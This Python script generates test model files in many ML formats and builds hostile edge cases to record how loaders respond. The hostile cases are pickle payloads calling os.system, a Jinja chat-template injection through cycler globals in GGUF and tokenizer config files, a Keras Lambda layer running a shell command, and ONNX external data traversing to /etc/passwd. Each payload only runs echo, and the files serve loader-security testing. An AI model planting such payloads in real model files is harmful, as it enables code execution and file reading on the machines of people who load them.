#!/usr/bin/env -S uv run --script
# /// script
# requires-python = ">=3.12,<3.14"
# dependencies = ["numpy", "torch>=2.15,<2.16", "coremltools", "scikit-learn", "joblib", "gguf", "tokenizers<1", "jinja2", "onnx",
#   "onnxruntime", "tensorflow", "keras"]
# ///
# The 2x2 linear model of statistics_ml.py (weight [[1, 2], [3, 4]], bias [0.5, -0.5]) in more ML formats, and model
# files that run code or read outside their directory when loaded. torch < 2.16: 2.16 removed TorchScript (torch.jit.script/load); tokenizers < 1: 1.0 removed trainers. data/ml/expected.json has outputs and loader results.
# data/ml/: TorchScript, torch.export .pt2, Core ML, scikit-learn joblib, Keras 3 .keras, TFLite, ONNX with external data, tokenizer.json
# data/edge_case/: Keras Lambda layer (.keras, legacy .h5), joblib and NumPy object array pickles, GGUF and
#   tokenizer_config.json with a Jinja chat template escaping the sandbox, ONNX external data pointing at ../../etc/passwd
# Every payload runs `echo`.
import json
import os
import shutil
from pathlib import Path

os.environ.setdefault('KERAS_BACKEND', 'tensorflow')
os.environ.setdefault('TF_CPP_MIN_LOG_LEVEL', '2')

import numpy as np

data_dir = Path(__file__).resolve().parent.parent
ml_dir, edge = data_dir / 'ml', data_dir / 'edge_case'
WEIGHT = np.array([[1, 2], [3, 4]], dtype=np.float32)
BIAS = np.array([0.5, -0.5], dtype=np.float32)
X = np.array([[1, 1]], dtype=np.float32)
LINEAR_OUT = (X @ WEIGHT.T + BIAS).tolist()  # torch.nn.Linear convention: x W^T + b
MATMUL_OUT = (X @ WEIGHT + BIAS).tolist()  # the existing linear_2x2.onnx: MatMul(x, W) + b
SSTI = "{{ cycler.__init__.__globals__.os.popen('echo test_files: code ran from a chat template').read() }}"
CHAT_TEMPLATE = "{% for message in messages %}<|{{ message['role'] }}|>{{ message['content'] }}\n{% endfor %}" + SSTI
expected = {}


def rel(path):
    return str(path.relative_to(data_dir.parent))


def outcome(fn, *errors):
    try:
        return {'ok': fn()}
    except errors as e:
        return {'error': f'{type(e).__name__}: {str(e).replace(str(data_dir.parent) + "/", "").splitlines()[0][:200]}'}


class EchoOnUnpickle:
    def __reduce__(self):
        return os.system, ('echo test_files: code ran while unpickling',)


def torch_formats():
    import coremltools as ct
    import torch

    linear = torch.nn.Linear(2, 2)
    with torch.no_grad():
        linear.weight.copy_(torch.from_numpy(WEIGHT))
        linear.bias.copy_(torch.from_numpy(BIAS))
    linear.eval()
    scripted = torch.jit.script(linear)
    scripted.save(str(ml_dir / 'linear_2x2_torchscript.pt'))
    out = torch.jit.load(str(ml_dir / 'linear_2x2_torchscript.pt'))(torch.from_numpy(X)).tolist()
    assert np.allclose(out, LINEAR_OUT)
    expected[rel(ml_dir / 'linear_2x2_torchscript.pt')] = {'input': X.tolist(), 'output': out, 'load': 'torch.jit.load'}

    exported = torch.export.export(linear, (torch.from_numpy(X),))
    torch.export.save(exported, ml_dir / 'linear_2x2_exported.pt2')
    out = torch.export.load(ml_dir / 'linear_2x2_exported.pt2').module()(torch.from_numpy(X)).tolist()
    assert np.allclose(out, LINEAR_OUT)
    expected[rel(ml_dir / 'linear_2x2_exported.pt2')] = {'input': X.tolist(), 'output': out, 'load': 'torch.export.load'}

    traced = torch.jit.trace(linear, torch.from_numpy(X))
    target = ml_dir / 'linear_2x2.mlpackage'
    shutil.rmtree(target, ignore_errors=True)
    model = ct.convert(traced, inputs=[ct.TensorType(name='x', shape=(1, 2))], outputs=[ct.TensorType(name='y')],
                       convert_to='mlprogram', minimum_deployment_target=ct.target.macOS13)
    model.short_description = 'test_files linear 2x2'
    model.save(str(target))
    try:
        result = ct.models.MLModel(str(target)).predict({'x': X})['y'].tolist()
        assert np.allclose(result, LINEAR_OUT)
    except RuntimeError as e:  # predict needs the Core ML framework (macOS only)
        result = f'not run: {e}'
    expected[rel(target)] = {'input': X.tolist(), 'output': LINEAR_OUT, 'coremltools predict': result}


def sklearn_joblib():
    import joblib
    from sklearn.linear_model import LinearRegression

    model = LinearRegression()
    model.coef_, model.intercept_, model.n_features_in_ = WEIGHT.astype(np.float64), BIAS.astype(np.float64), 2
    joblib.dump(model, ml_dir / 'linear_2x2_sklearn.joblib')
    out = joblib.load(ml_dir / 'linear_2x2_sklearn.joblib').predict(X).tolist()
    assert np.allclose(out, LINEAR_OUT)
    expected[rel(ml_dir / 'linear_2x2_sklearn.joblib')] = {'input': X.tolist(), 'output': out, 'note': 'joblib.load unpickles: trust only own files'}

    joblib.dump(EchoOnUnpickle(), edge / 'joblib_pickle_code_execution_echo.joblib')
    expected[rel(edge / 'joblib_pickle_code_execution_echo.joblib')] = {'joblib.load': 'runs echo'}
    np.save(edge / 'numpy_object_array_pickle_code_execution_echo.npy', np.array([EchoOnUnpickle()], dtype=object), allow_pickle=True)
    expected[rel(edge / 'numpy_object_array_pickle_code_execution_echo.npy')] = {
        'np.load (allow_pickle=False, default)': outcome(lambda: np.load(edge / 'numpy_object_array_pickle_code_execution_echo.npy').tolist(), ValueError),
        'np.load(allow_pickle=True)': 'runs echo',
    }


def chat_templates():
    import gguf
    from jinja2 import TemplateSyntaxError
    from jinja2.exceptions import SecurityError
    from jinja2.sandbox import ImmutableSandboxedEnvironment
    from tokenizers import Tokenizer, models, pre_tokenizers, trainers

    path = edge / 'gguf_chat_template_jinja_ssti_echo.gguf'
    writer = gguf.GGUFWriter(str(path), 'llama')
    writer.add_name('linear_2x2 with hostile chat template')
    writer.add_chat_template(CHAT_TEMPLATE)
    writer.add_tensor('linear.weight', WEIGHT)
    writer.add_tensor('linear.bias', BIAS)
    writer.write_header_to_file()
    writer.write_kv_data_to_file()
    writer.write_tensors_to_file()
    writer.close()
    field = gguf.GGUFReader(str(path)).fields['tokenizer.chat_template']
    assert bytes(field.parts[field.data[0]]).decode() == CHAT_TEMPLATE
    messages = [{'role': 'user', 'content': 'hello'}]
    sandboxed = outcome(lambda: ImmutableSandboxedEnvironment().from_string(CHAT_TEMPLATE).render(messages=messages), SecurityError, TemplateSyntaxError)
    expected[rel(path)] = {
        'tokenizer.chat_template': CHAT_TEMPLATE,
        'jinja2 ImmutableSandboxedEnvironment': sandboxed,
        'jinja2 Environment (no sandbox)': 'runs echo (llama-cpp-python before 0.2.72, CVE-2024-34359)',
    }

    lorem = (data_dir.parent / 'crypto' / 'encrypted' / '_sourcefiles' / 'lorem.txt').read_text()
    tokenizer = Tokenizer(models.BPE(unk_token='[UNK]'))
    tokenizer.pre_tokenizer = pre_tokenizers.Whitespace()
    tokenizer.train_from_iterator([lorem, ' '.join(json.loads((data_dir / 'countryinfo.json').read_text()))],
                                  trainers.BpeTrainer(vocab_size=200, special_tokens=['[UNK]', '<|user|>', '<|assistant|>'], show_progress=False))
    tokenizer.save(str(ml_dir / 'tokenizer.json'))
    encoded = Tokenizer.from_file(str(ml_dir / 'tokenizer.json')).encode('Lorem ipsum china')
    expected[rel(ml_dir / 'tokenizer.json')] = {'model': 'BPE', 'vocab_size': tokenizer.get_vocab_size(), 'encode("Lorem ipsum china")': encoded.tokens}

    config = {'tokenizer_class': 'PreTrainedTokenizerFast', 'bos_token': '<|user|>', 'eos_token': '<|assistant|>',
              'unk_token': '[UNK]', 'model_max_length': 512, 'chat_template': CHAT_TEMPLATE}
    path = edge / 'tokenizer_config_chat_template_ssti_echo.json'
    path.write_text(json.dumps(config, indent=2) + '\n')
    expected[rel(path)] = {'chat_template': CHAT_TEMPLATE, 'jinja2 ImmutableSandboxedEnvironment': sandboxed,
                           'note': 'pair with data/ml/tokenizer.json; transformers renders chat templates in the sandbox'}


def onnx_external_data():
    import onnx
    import onnx.numpy_helper
    import onnxruntime
    from onnx import TensorProto, helper
    from onnx.external_data_helper import set_external_data

    def model():
        graph = helper.make_graph(
            [helper.make_node('MatMul', ['x', 'weight'], ['xw']), helper.make_node('Add', ['xw', 'bias'], ['y'])],
            'linear_2x2',
            [helper.make_tensor_value_info('x', TensorProto.FLOAT, [1, 2])],
            [helper.make_tensor_value_info('y', TensorProto.FLOAT, [1, 2])],
            initializer=[onnx.numpy_helper.from_array(WEIGHT.astype(np.float32), 'weight'),
                         onnx.numpy_helper.from_array(BIAS.astype(np.float32), 'bias')])
        m = helper.make_model(graph, producer_name='test_files', opset_imports=[helper.make_opsetid('', 13)])
        m.ir_version = 8
        return m

    path = ml_dir / 'linear_2x2_external_data.onnx'
    (ml_dir / 'linear_2x2_external_data.onnx.data').unlink(missing_ok=True)  # onnx.save appends to an existing data file
    onnx.save(model(), path, save_as_external_data=True, all_tensors_to_one_file=True,
              location='linear_2x2_external_data.onnx.data', size_threshold=0)
    out = onnxruntime.InferenceSession(str(path)).run(None, {'x': X})[0].tolist()
    assert np.allclose(out, MATMUL_OUT)
    expected[rel(path)] = {'input': X.tolist(), 'output': out, 'external data': 'linear_2x2_external_data.onnx.data'}

    hostile = model()
    for tensor in hostile.graph.initializer:
        set_external_data(tensor, location='../../../../../../../../../../etc/passwd', offset=0, length=16 if tensor.name == 'weight' else 8)
        tensor.ClearField('raw_data')
    path = edge / 'onnx_external_data_path_traversal_etc_passwd.onnx'
    onnx.save(hostile, path)
    expected[rel(path)] = {
        'external data location': '../../../../../../../../../../etc/passwd',
        f'onnx {onnx.__version__} onnx.load': outcome(lambda: bool(onnx.load(str(path))), onnx.checker.ValidationError, ValueError, OSError),
        f'onnxruntime {onnxruntime.__version__} InferenceSession': ort_outcome(onnxruntime, path),
        'note': 'onnx >= 1.16 and onnxruntime reject paths outside the model directory (CVE-2024-27318, CVE-2024-5187 family)',
    }


def ort_outcome(onnxruntime, path):
    errors = (onnxruntime.capi.onnxruntime_pybind11_state.Fail, onnxruntime.capi.onnxruntime_pybind11_state.InvalidArgument)
    try:
        onnxruntime.InferenceSession(str(path))
    except errors as e:
        return {'error': f'{type(e).__name__}: {str(e).replace(str(data_dir.parent) + "/", "").splitlines()[0][:200]}'}
    return {'ok': 'loaded: weights read from outside the model directory'}


def keras_formats():
    import keras
    import tensorflow as tf

    model = keras.Sequential([keras.Input(shape=(2,), name='x'), keras.layers.Dense(2, name='linear')], name='linear_2x2')
    model.get_layer('linear').set_weights([WEIGHT.T, BIAS])
    model.save(ml_dir / 'linear_2x2.keras')
    out = keras.saving.load_model(ml_dir / 'linear_2x2.keras').predict(X, verbose=0).tolist()
    assert np.allclose(out, LINEAR_OUT)
    expected[rel(ml_dir / 'linear_2x2.keras')] = {'input': X.tolist(), 'output': out, 'load': 'keras.saving.load_model'}

    converter = tf.lite.TFLiteConverter.from_keras_model(model)
    (ml_dir / 'linear_2x2.tflite').write_bytes(converter.convert())
    interpreter = tf.lite.Interpreter(model_path=str(ml_dir / 'linear_2x2.tflite'))
    interpreter.allocate_tensors()
    interpreter.set_tensor(interpreter.get_input_details()[0]['index'], X)
    interpreter.invoke()
    out = interpreter.get_tensor(interpreter.get_output_details()[0]['index']).tolist()
    assert np.allclose(out, LINEAR_OUT)
    expected[rel(ml_dir / 'linear_2x2.tflite')] = {'input': X.tolist(), 'output': out, 'load': 'tf.lite.Interpreter'}

    hostile = keras.Sequential([
        keras.Input(shape=(2,), name='x'),
        keras.layers.Lambda(lambda t: (__import__('os').system('echo test_files: code ran from a Keras Lambda layer'), t)[1], name='echo'),
        keras.layers.Dense(2, name='linear'),
    ], name='lambda_echo')
    hostile.get_layer('linear').set_weights([WEIGHT.T, BIAS])
    for suffix in ('.keras', '.h5'):
        path = edge / f'keras_lambda_layer_code_execution_echo{suffix}'
        hostile.save(path)
        expected[rel(path)] = {
            f'keras {keras.__version__} load_model (safe_mode=True, default)': outcome(lambda: bool(keras.saving.load_model(path)), ValueError, TypeError),
            'load_model(safe_mode=False)': 'runs echo while rebuilding the Lambda layer',
        }


def main():
    torch_formats()
    sklearn_joblib()
    chat_templates()
    onnx_external_data()
    keras_formats()
    (ml_dir / 'expected.json').write_text(json.dumps(expected, indent=2, ensure_ascii=False, sort_keys=True) + '\n')
    print(json.dumps(expected, indent=1, ensure_ascii=False)[:4000])


if __name__ == '__main__':
    main()
